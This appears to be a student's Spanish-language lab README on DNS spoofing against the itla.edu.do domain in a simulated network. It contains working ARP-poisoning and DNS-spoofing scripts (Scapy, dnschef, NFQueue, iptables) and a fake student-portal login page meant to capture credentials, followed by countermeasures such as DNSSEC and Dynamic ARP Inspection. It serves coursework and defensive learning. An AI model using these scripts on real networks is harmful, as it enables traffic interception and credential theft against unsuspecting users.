🟡 Lab — DNS Spoofing / DNS Poisoning
ITLA | Seguridad de Redes | Matrícula: 2025-0730 | Arlene | Junio 2026
> ⚠️ **ADVERTENCIA:** Este repositorio es de uso exclusivamente académico en entornos de laboratorio controlados (GNS3 / PNET Lab). La ejecución de estos ataques en redes de producción es **ilegal y antiética.**
---
📋 Objetivo del Laboratorio
Realizar DNS Spoofing sobre el dominio `itla.edu.do` para que los clientes en la red reciban como respuesta DNS la IP del servidor web malicioso del atacante (`192.168.30.50`) en lugar de la IP legítima. El ataque combina:
ARP Poisoning para posicionarse como Man-in-the-Middle (MitM).
DNS Spoofing para interceptar y falsificar respuestas DNS.
Servidor web falso que simula el portal estudiantil de ITLA para capturar credenciales.
---
🗂️ Contenido del Repositorio
```
lab-dns-spoofing-itla-2025-0730/
├── README.md                ← Este archivo
├── arp_poison.py            ← Script ARP Poisoning (MitM)
├── dns_spoof_dnschef.sh     ← Script DNS Spoofing con dnschef
├── dns_spoof_scapy.py       ← Script DNS Spoofing con Scapy + NFQueue
├── fake_web.py              ← Servidor web falso de itla.edu.do
├── capturas/                ← Screenshots del laboratorio
└── video_link.md            ← Enlace al video de YouTube
```
---
🌐 Documentación de la Red
Topología
```
R1 → SW-1 → SW-2 → {Cliente, Atacante, Linux}

R1   e0/0  ──── SW-1  e0/0   (troncal 802.1Q)
SW-1 e0/1  ──── SW-2  e0/0   (troncal 802.1Q)
SW-2 e0/1  ──── Cliente eth1  (acceso VLAN 10) ← VÍCTIMA
SW-2 e0/2  ──── Atacante e0   (acceso VLAN 10) ← ATACANTE
SW-2 e0/3  ──── Linux e0      (acceso VLAN 20) ← SERVIDOR DNS LEGÍTIMO
```
Tabla de Direccionamiento IP
Dispositivo	Interfaz	Dirección IP	Máscara	VLAN
R1	e0/0.10	192.168.30.1	255.255.255.0	10
R1	e0/0.20	192.168.7.1	255.255.255.0	20
R1	e0/0.99	192.168.99.1	255.255.255.0	99
SW-1	VLAN 99	192.168.99.2	255.255.255.0	99
SW-2	VLAN 99	192.168.99.3	255.255.255.0	99
Cliente (Víctima)	eth1	192.168.30.15	255.255.255.0	10
Atacante	e0	192.168.30.50	255.255.255.0	10
Linux (DNS legítimo)	e0	192.168.7.10	255.255.255.0	20
VLANs Definidas
VLAN ID	Nombre	Subred
10	USUARIOS	192.168.30.0/24
20	SERVIDORES	192.168.7.0/24
99	GESTION	192.168.99.0/24
---
⚙️ Parámetros del Ataque
Parámetro	Valor	Descripción
Interfaz	`eth0`	Interfaz del atacante en VLAN 10
IP Atacante	`192.168.30.50`	IP del servidor web falso
IP Víctima	`192.168.30.15`	IP del cliente a engañar
IP Gateway	`192.168.30.1`	Gateway R1 (sub-interfaz VLAN 10)
Dominio objetivo	`itla.edu.do`	Dominio a falsificar
Puerto DNS	`53/UDP`	Puerto estándar DNS
Puerto Web falso	`80/TCP`	Servidor Python/Apache en atacante
Herramientas	`Scapy, dnschef, NFQueue`	Scripts Python y utilidades de red
---
🛠️ Requisitos de Instalación
```bash
# Sistema operativo: Kali Linux (en GNS3/PNET Lab)

# Instalar dependencias Python
sudo pip3 install scapy netfilterqueue

# Instalar dnschef
sudo pip3 install dnschef
# o
sudo apt install python3-dnschef -y

# Instalar apache2 (opcional, se usa fake_web.py en su lugar)
sudo apt install apache2 -y

# Verificar
python3 -c "from scapy.all import *; print('Scapy OK')"
dnschef --help
```
---
📄 Scripts
Script 3A — `arp_poison.py`
Envía respuestas ARP falsas continuas para posicionarse como MitM entre el Cliente y el Gateway, logrando interceptar todo el tráfico de la víctima, incluyendo sus consultas DNS.
```python
#!/usr/bin/env python3
# arp_poison.py — ARP MitM para DNS Spoofing
# Matrícula: 2025-0730 | ITLA
# Requisito: pip install scapy
# Ejecución: sudo python3 arp_poison.py

from scapy.all import *
import time, os, sys

VICTIM_IP  = '192.168.30.15'  # Cliente
GATEWAY_IP = '192.168.30.1'   # R1 VLAN 10
IFACE      = 'eth0'

def get_mac(ip):
    ans = srp1(Ether(dst='ff:ff:ff:ff:ff:ff') / ARP(pdst=ip),
               iface=IFACE, timeout=2, verbose=False)
    return ans[Ether].src if ans else None

def poison(target_ip, spoof_ip, target_mac):
    pkt = ARP(op=2, pdst=target_ip, psrc=spoof_ip, hwdst=target_mac)
    send(pkt, iface=IFACE, verbose=False)

def restore(target_ip, real_ip, target_mac, real_mac):
    pkt = ARP(op=2, pdst=target_ip, psrc=real_ip,
              hwdst=target_mac, hwsrc=real_mac)
    send(pkt, count=5, iface=IFACE, verbose=False)

def main():
    os.system('echo 1 > /proc/sys/net/ipv4/ip_forward')
    victim_mac  = get_mac(VICTIM_IP)
    gateway_mac = get_mac(GATEWAY_IP)
    if not victim_mac or not gateway_mac:
        print('[ERROR] No se pudo obtener MAC. Verificar conectividad.')
        sys.exit(1)
    print(f'[+] Víctima:  {VICTIM_IP} ({victim_mac})')
    print(f'[+] Gateway:  {GATEWAY_IP} ({gateway_mac})')
    print('[*] Iniciando ARP Poisoning... Ctrl+C para detener.')
    try:
        while True:
            poison(VICTIM_IP,  GATEWAY_IP, victim_mac)
            poison(GATEWAY_IP, VICTIM_IP,  gateway_mac)
            time.sleep(2)
    except KeyboardInterrupt:
        print('\n[!] Restaurando ARP...')
        restore(VICTIM_IP,  GATEWAY_IP, victim_mac, gateway_mac)
        restore(GATEWAY_IP, VICTIM_IP,  gateway_mac, victim_mac)
        os.system('echo 0 > /proc/sys/net/ipv4/ip_forward')
        print('[+] ARP restaurado.')

if __name__ == '__main__':
    main()
```
Uso:
```bash
sudo python3 arp_poison.py
```
Salida esperada:
```
[+] Víctima:  192.168.30.15 (aa:bb:cc:dd:ee:ff)
[+] Gateway:  192.168.30.1  (11:22:33:44:55:66)
[*] Iniciando ARP Poisoning... Ctrl+C para detener.
```
---
Script 3B — `dns_spoof_dnschef.sh`
Levanta `dnschef` como servidor DNS proxy que responde con la IP del atacante para el dominio `itla.edu.do`, y redirige el tráfico DNS de la víctima hacia él mediante `iptables`.
```bash
#!/bin/bash
# dns_spoof_dnschef.sh — DNS Spoofing con dnschef
# Matrícula: 2025-0730 | ITLA
# Requisito: pip install dnschef
# Ejecución: sudo bash dns_spoof_dnschef.sh

ATTACKER_IP='192.168.30.50'
FAKE_DOMAIN='itla.edu.do'
IFACE='eth0'

echo '============================================'
echo '  DNS Spoofing - ITLA 2025-0730'
echo '  Dominio objetivo: '$FAKE_DOMAIN
echo '  Redirigiendo a:   '$ATTACKER_IP
echo '============================================'

# Habilitar forwarding (ejecutar arp_poison.py primero)
echo 1 > /proc/sys/net/ipv4/ip_forward

# Redirigir consultas DNS de la víctima al puerto 5353
iptables -t nat -A PREROUTING -p udp --dport 53 -j REDIRECT --to-port 5353
iptables -t nat -A PREROUTING -p tcp --dport 53 -j REDIRECT --to-port 5353

echo '[*] Iniciando dnschef...'
dnschef --fakeip $ATTACKER_IP \
        --fakedomains $FAKE_DOMAIN \
        --interface $ATTACKER_IP \
        --port 5353 \
        --logfile /tmp/dns_spoof.log &
DNSPID=$!

echo '[+] dnschef corriendo (PID '$DNSPID')'
echo '[+] Ahora ejecutar en otra terminal: sudo python3 arp_poison.py'
echo '[!] Ctrl+C para detener'

trap 'echo "[!] Deteniendo..."; kill $DNSPID; iptables -t nat -F; echo 0 > /proc/sys/net/ipv4/ip_forward' INT
wait $DNSPID
```
Uso:
```bash
sudo bash dns_spoof_dnschef.sh
```
---
Script 3C — `fake_web.py`
Servidor web Python que simula el portal estudiantil de ITLA. Captura y registra cada conexión entrante.
```python
#!/usr/bin/env python3
# fake_web.py — Servidor web falso para itla.edu.do
# Matrícula: 2025-0730 | ITLA
# Ejecución: sudo python3 fake_web.py

from http.server import HTTPServer, BaseHTTPRequestHandler
import datetime

HTML = '''<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <title>ITLA - Instituto Tecnologico de las Americas</title>
  <style>
    body { font-family: Arial; background: #1F3864; color: white;
           text-align: center; padding: 50px; }
    .box { background: #2E75B6; padding: 40px; border-radius: 10px;
           max-width: 500px; margin: auto; }
    input { width: 80%; padding: 10px; margin: 10px;
            border: none; border-radius: 5px; }
    button { background: #C00000; color: white; padding: 10px 30px;
             border: none; border-radius: 5px; cursor: pointer; }
  </style>
</head>
<body>
  <div class="box">
    <h1>ITLA Portal Estudiantil</h1>
    <p>Ingrese sus credenciales</p>
    <input type="text" placeholder="Matricula (ej: 2025-0730)">
    <input type="password" placeholder="Contrasena">
    <br><button>Iniciar Sesion</button>
    <p style="font-size:10px;color:#aaa">
      DEMO - LAB ITLA 2025-0730 - SOLO ACADEMICO
    </p>
  </div>
</body>
</html>'''

class FakeITLA(BaseHTTPRequestHandler):
    def do_GET(self):
        ts = datetime.datetime.now().strftime('%H:%M:%S')
        print(f'[{ts}] Conexion recibida de {self.client_address[0]}')
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.end_headers()
        self.wfile.write(HTML.encode())

    def log_message(self, fmt, *args):
        pass  # silenciar log por defecto

if __name__ == '__main__':
    print('[*] Servidor web falso itla.edu.do corriendo en :80')
    print('[*] Matrícula: 2025-0730 | ITLA')
    HTTPServer(('0.0.0.0', 80), FakeITLA).serve_forever()
```
Uso:
```bash
sudo python3 fake_web.py
```
Salida al recibir conexiones:
```
[*] Servidor web falso itla.edu.do corriendo en :80
[14:32:01] Conexion recibida de 192.168.30.15
[14:32:01] Conexion recibida de 192.168.30.15
```
---
Script 3D — `dns_spoof_scapy.py`
Alternativa al método dnschef. Intercepts paquetes DNS directamente con NFQueue y responde con la IP falsa antes que el servidor legítimo.
```python
#!/usr/bin/env python3
# dns_spoof_scapy.py — DNS Spoofing con Scapy + NFQueue
# Matrícula: 2025-0730 | ITLA
# Requisito: pip install scapy netfilterqueue
# Ejecución: sudo python3 dns_spoof_scapy.py

from scapy.all import *
from netfilterqueue import NetfilterQueue
import os

SPOOF_DOMAIN = b'itla.edu.do.'
FAKE_IP      = '192.168.30.50'

def process_packet(packet):
    pkt = IP(packet.get_payload())
    if pkt.haslayer(DNSQR):
        qname = pkt[DNSQR].qname
        if SPOOF_DOMAIN in qname:
            print(f'[!] Interceptada consulta DNS: {qname.decode()} -> {FAKE_IP}')
            spoofed = IP(dst=pkt[IP].src, src=pkt[IP].dst) / \
                      UDP(dport=pkt[UDP].sport, sport=53) / \
                      DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                          an=DNSRR(rrname=qname, ttl=10, rdata=FAKE_IP))
            send(spoofed, verbose=False)
            packet.drop()
            return
    packet.accept()

def main():
    os.system('iptables -I FORWARD -j NFQUEUE --queue-num 0')
    os.system('iptables -I OUTPUT  -j NFQUEUE --queue-num 0')
    print(f'[*] DNS Spoofing activo: {SPOOF_DOMAIN.decode()} -> {FAKE_IP}')
    nfq = NetfilterQueue()
    nfq.bind(0, process_packet)
    try:
        nfq.run()
    except KeyboardInterrupt:
        print('\n[!] Deteniendo...')
    finally:
        os.system('iptables -D FORWARD -j NFQUEUE --queue-num 0')
        os.system('iptables -D OUTPUT  -j NFQUEUE --queue-num 0')

if __name__ == '__main__':
    main()
```
Uso:
```bash
sudo python3 dns_spoof_scapy.py
```
Salida esperada:
```
[*] DNS Spoofing activo: itla.edu.do. -> 192.168.30.50
[!] Interceptada consulta DNS: itla.edu.do. -> 192.168.30.50
[!] Interceptada consulta DNS: itla.edu.do. -> 192.168.30.50
```
---
🔬 Documentación del Funcionamiento
```
┌──────────────────────────────────────────────────────────────────────┐
│              CÓMO FUNCIONA EL ATAQUE DNS SPOOFING                    │
├──────────────────────────────────────────────────────────────────────┤
│                                                                        │
│  FASE 1 — ARP Poisoning (Man-in-the-Middle)                          │
│  ─────────────────────────────────────────────────────────────────── │
│  Atacante envía ARP replies falsos:                                   │
│    A la Víctima:  "El Gateway (192.168.30.1) está en mi MAC"         │
│    Al Gateway:    "La Víctima (192.168.30.15) está en mi MAC"        │
│                                                                        │
│  Todo el tráfico de la víctima pasa ahora por el atacante.           │
│                                                                        │
│  FASE 2 — Intercepción DNS                                            │
│  ─────────────────────────────────────────────────────────────────── │
│  Víctima consulta: "¿Cuál es la IP de itla.edu.do?"                  │
│  Paquete UDP:53 llega al atacante (MitM).                            │
│  Atacante responde antes que el servidor DNS legítimo:               │
│    "itla.edu.do → 192.168.30.50" (IP del atacante)                  │
│                                                                        │
│  FASE 3 — Portal falso                                                │
│  ─────────────────────────────────────────────────────────────────── │
│  Víctima abre el navegador → va a itla.edu.do                        │
│  Recibe la IP falsa → se conecta a fake_web.py (puerto 80)          │
│  Ve un portal idéntico al de ITLA → ingresa sus credenciales         │
│  Atacante captura usuario y contraseña.                               │
└──────────────────────────────────────────────────────────────────────┘
```
Flujo completo del ataque:
```
Víctima  →  DNS query "itla.edu.do"  →  Atacante (MitM)
Atacante →  DNS reply: 192.168.30.50  →  Víctima
Víctima  →  HTTP GET itla.edu.do     →  192.168.30.50 (fake_web.py)
Atacante →  Página falsa ITLA        →  Víctima captura credenciales
```
---
🔄 Orden de Ejecución del Ataque
```bash
# Terminal 1: Levantar el servidor web falso
sudo python3 fake_web.py

# Terminal 2: Iniciar el DNS Spoofer
sudo bash dns_spoof_dnschef.sh
# o alternativa:
sudo python3 dns_spoof_scapy.py

# Terminal 3: Iniciar el ARP Poisoning (MitM)
sudo python3 arp_poison.py
```
---
🛡️ Contramedidas y Mitigación
1. DNSSEC en el servidor DNS (BIND9)
```bash
# /etc/bind/named.conf.options
options {
    dnssec-enable yes;
    dnssec-validation auto;
    dnssec-lookaside auto;
};
```
DNSSEC firma criptográficamente los registros DNS. Una respuesta falsificada no puede reproducir la firma válida y es rechazada por el cliente.
2. DNS sobre HTTPS (DoH) o DNS sobre TLS (DoT)
```
DoH: https://cloudflare-dns.com/dns-query
DoT: 1.1.1.1:853
```
El tráfico DNS viaja cifrado. El atacante MitM no puede ver ni modificar las consultas.
3. Dynamic ARP Inspection (DAI) en switches Cisco
```
! Habilitar DHCP Snooping (base para DAI)
ip dhcp snooping
ip dhcp snooping vlan 10,20

! Habilitar DAI
ip arp inspection vlan 10,20

! Configurar interfaces
interface ethernet0/1
 ip dhcp snooping limit rate 15
 ip arp inspection limit rate 100
```
DAI valida que las respuestas ARP coincidan con la tabla de DHCP Snooping. Las respuestas ARP falsas son descartadas automáticamente.
4. Monitoreo de cambios ARP
Verificar la tabla ARP de la víctima para detectar duplicaciones de MAC sospechosas:
```bash
# En el host víctima (Linux)
arp -a
# Si dos IPs distintas tienen la misma MAC → posible ARP Poisoning
```
Resumen de contramedidas
Contramedida	Qué protege	Comando clave
DNSSEC	Respuestas DNS falsas	`dnssec-validation auto`
DoH / DoT	Intercepción DNS cifrada	Usar 1.1.1.1:853
DAI	ARP Poisoning	`ip arp inspection vlan X`
DHCP Snooping	Base para DAI	`ip dhcp snooping vlan X`
---
🎥 Video de Demostración
📺 Ver el video en: video_link.md
Lista de reproducción: `Laboratorio Seguridad de Redes - ITLA 2025-0730 - Arlene`
---
👩‍💻 Autora
Campo	Valor
Nombre	Arlene
Matrícula	2025-0730
Asignatura	Seguridad de la Información / Ciberseguridad
Instructor	Delis Martínez
Institución	ITLA — Instituto Tecnológico de las Américas
Fecha	Junio 2026
---
ITLA | Segu
